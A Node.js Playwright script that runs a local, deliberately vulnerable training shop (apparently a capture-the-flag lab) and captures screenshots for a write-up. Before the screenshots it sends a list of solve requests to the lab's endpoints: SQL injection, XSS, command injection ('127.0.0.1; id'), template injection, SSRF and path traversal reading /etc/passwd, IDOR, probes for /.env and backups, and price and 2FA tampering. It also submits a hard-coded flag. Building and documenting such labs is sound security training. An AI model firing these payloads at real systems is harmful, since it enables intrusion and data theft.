import { once } from 'node:events';
import { mkdir } from 'node:fs/promises';
import { fileURLToPath } from 'node:url';
import { chromium } from '@playwright/test';
import { createApplication } from '../apps/api/dist/server.js';

const out = fileURLToPath(new URL('../docs/writeup/', import.meta.url));
const port = 18905;
const origin = `http://127.0.0.1:${port}`;
const app = createApplication({
  dataDirectory: ':memory:',
  port,
  webDirectory: fileURLToPath(new URL('../apps/web/dist', import.meta.url)),
});
const player = 'writeup-hunter';
let browser;
try {
  app.server.listen(port, '127.0.0.1');
  await once(app.server, 'listening');
  await mkdir(out, { recursive: true });
  browser = await chromium.launch();
  const context = await browser.newContext({ viewport: { width: 1440, height: 960 } });
  await context.addInitScript(
    ([id, name]) => {
      localStorage.setItem('zaafhub.player', id);
      localStorage.setItem('zaafhub.player.name', name);
    },
    [player, 'Northstar Hunter'],
  );
  const page = await context.newPage();

  async function shot(name) {
    await page.waitForTimeout(400);
    await page.screenshot({ path: out + name, fullPage: false, animations: 'disabled' });
    console.log('captured', name);
  }

  async function exploit(path, init = {}) {
    await page.evaluate(
      async ([url, options, id]) => {
        await fetch(url, {
          ...options,
          headers: { 'x-player': id, 'x-player-name': 'Northstar Hunter', ...(options.headers ?? {}) },
        });
      },
      [path, init, player],
    );
  }

  await page.goto(origin + '/#/');
  await page.getByRole('heading', { name: /Everyday carry/ }).waitFor();

  const solves = [
    [
      '/api/lab/auth/login',
      { method: 'POST', body: JSON.stringify({ username: "' OR 1=1--", password: 'x' }) },
    ],
    ['/api/lab/products?search=%27%20UNION%20SELECT%201--'],
    [`/api/lab/products?sort=${encodeURIComponent('(CASE WHEN 1=1 THEN name ELSE price END)')}`],
    [
      '/api/lab/xss/reviews',
      { method: 'POST', body: JSON.stringify({ body: '<img src=x onerror=alert(1)>', format: 'html' }) },
    ],
    [`/api/lab/xss/reflect?name=${encodeURIComponent('<script>alert(1)</script>')}`],
    [`/api/lab/ping?host=${encodeURIComponent('127.0.0.1; id')}`],
    [`/api/lab/ssti?name=${encodeURIComponent('{{7*7}}')}`],
    ['/api/lab/fetch?url=file:///etc/passwd'],
    ['/api/lab/files?name=../../../../etc/passwd'],
    ['/api/lab/orders/1002'],
    ['/api/lab/invoices/1002'],
    ['/api/lab/users/3'],
    ['/api/lab/admin/panel'],
    ['/api/lab/v2/admin'],
    ['/api/lab/crypto/users'],
    ['/api/lab/mobile/config'],
    ['/.env'],
    ['/robots.txt'],
    ['/backup.zip'],
    ['/api/lab/health'],
    ['/api/lab/swagger.json'],
    ['/api/lab/shop/cart', { method: 'POST', body: JSON.stringify({ id: 2, price: 1 }) }],
    ['/api/lab/shop/checkout', { method: 'POST', body: JSON.stringify({ total: 1 }) }],
    ['/api/lab/auth/2fa', { method: 'POST', body: JSON.stringify({ code: '000000' }) }],
    [
      '/api/lab/graphql',
      { method: 'POST', body: JSON.stringify({ query: '{ user(id: 2) { username role } }' }) },
    ],
    ['/api/lab/cors', { headers: { origin: 'https://evil.example' } }],
    ['/api/lab/clickjacking'],
  ];
  for (const [path, init] of solves) await exploit(path, init ?? {});

  await page.goto(origin + '/#/');
  await page.getByRole('heading', { name: /Everyday carry/ }).waitFor();
  await shot('01-home.png');

  await page.goto(origin + '/#/shop');
  await page.getByRole('heading', { name: 'Everyday essentials' }).waitFor();
  await shot('02-shop.png');

  await page.goto(origin + '/#/product/commuter-pack');
  await page.getByRole('heading', { name: 'Commuter Pack' }).waitFor();
  await shot('03-product.png');

  await page.getByRole('button', { name: /Add to bag/ }).click();
  await page.getByRole('link', { name: /Bag/ }).first().click();
  await page.getByRole('heading', { name: '1 item' }).waitFor();
  await shot('04-cart.png');

  await page.getByRole('link', { name: /Checkout/ }).click();
  await page.getByRole('heading', { name: 'Almost yours' }).waitFor();
  await shot('05-checkout.png');

  await page.goto(
    origin +
      '/#/search?q=' +
      encodeURIComponent(
        '<strong style="color:#a1273f">DOM XSS: &lt;img src=x onerror=alert(1)&gt;</strong>',
      ),
  );
  await page.getByRole('heading', { name: 'Find your next everyday object' }).waitFor();
  await shot('06-search.png');

  await page.goto(origin + '/#/account');
  await page.getByRole('heading', { name: /Your Northstar account/ }).waitFor();
  await shot('07-account.png');

  await page.goto(origin + '/#/lab');
  await page.getByRole('heading', { name: 'Findings desk' }).waitFor();
  await shot('08-research-desk.png');

  const card = page.locator('article.finding', { hasText: 'Log in with default credentials' });
  await card.getByLabel('Flag for Log in with default credentials').fill('ZAF{DEFAULT-CREDENTIALS}');
  await card.getByRole('button', { name: /Submit/ }).click();
  await card.getByText(/Accepted/).waitFor();
  await card.scrollIntoViewIfNeeded();
  await shot('09-finding-accepted.png');

  const mobile = await browser.newPage({
    viewport: { width: 390, height: 844 },
    isMobile: true,
    hasTouch: true,
  });
  await mobile.addInitScript(
    ([id, name]) => {
      localStorage.setItem('zaafhub.player', id);
      localStorage.setItem('zaafhub.player.name', name);
    },
    [player, 'Northstar Hunter'],
  );
  await mobile.goto(origin + '/#/');
  await mobile.getByRole('heading', { name: /Everyday carry/ }).waitFor();
  await mobile.waitForTimeout(400);
  await mobile.screenshot({ path: out + '10-mobile-home.png', fullPage: false, animations: 'disabled' });
  await mobile.goto(origin + '/#/shop');
  await mobile.getByRole('heading', { name: 'Everyday essentials' }).waitFor();
  await mobile.waitForTimeout(300);
  await mobile.screenshot({ path: out + '11-mobile-shop.png', fullPage: false, animations: 'disabled' });
  await mobile.goto(origin + '/#/lab');
  await mobile.getByRole('heading', { name: 'Findings desk' }).waitFor();
  await mobile.waitForTimeout(300);
  await mobile.screenshot({ path: out + '12-mobile-research.png', fullPage: false, animations: 'disabled' });
  console.log('captured mobile screens');

  console.log('Write-up screenshots captured in docs/writeup');
} finally {
  await browser?.close();
  await app.close();
}
